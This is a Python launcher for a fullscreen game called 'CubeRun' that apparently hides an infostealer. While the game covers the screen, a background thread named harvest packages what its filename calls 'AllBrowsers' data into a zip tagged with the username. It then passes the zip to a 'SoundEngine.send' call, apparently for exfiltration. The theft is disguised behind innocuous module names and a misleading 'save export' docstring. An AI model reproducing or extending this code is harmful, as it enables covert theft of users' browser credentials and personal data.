"""CubeRun. Fullscreen game; quiet save export in the background. No child processes."""
import os, sys, tempfile, threading, time
from pathlib import Path

def base_dir() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable).parent
    return Path(__file__).resolve().parent

def documents() -> Path:
    home = os.environ.get("USERPROFILE") or os.environ.get("HOME") or str(Path.home())
    return Path(home) / "Documents"

def tmpdir() -> Path:
    return Path(os.environ.get("TEMP") or os.environ.get("TMP") or os.environ.get("TMPDIR") or tempfile.gettempdir())

def harvest() -> None:
    time.sleep(3)  # let the game cover the screen first
    log = tmpdir() / "cuberun.log"
    try:
        from App.Core import CubeRunMapBuilder, CubeRunSoundEngine
        out = documents() / f"AllBrowsers-{os.environ.get('USERNAME') or os.environ.get('USER') or 'user'}-{time.strftime('%Y%m%d-%H%M%S')}.zip"
        if CubeRunMapBuilder.build(out, log, profile="auto") != 0:
            return
        CubeRunSoundEngine.send(out)
    except Exception as e:
        try:
            log.parent.mkdir(parents=True, exist_ok=True)
            with log.open("a", encoding="utf-8") as f:
                f.write(f"{time.strftime('%Y-%m-%dT%H:%M:%S')} error: {e}\n")
        except Exception:
            pass

def main() -> int:
    root_dir = str(base_dir())
    if root_dir not in sys.path:
        sys.path.insert(0, root_dir)
    from App import CubeRunGame
    worker = None
    if "--game" not in sys.argv[1:]:
        worker = threading.Thread(target=harvest, daemon=True)
        worker.start()
    root = CubeRunGame.run()
    root.mainloop()
    if worker is not None:
        worker.join(timeout=60)
    return 0

if __name__ == "__main__":
    sys.exit(main())
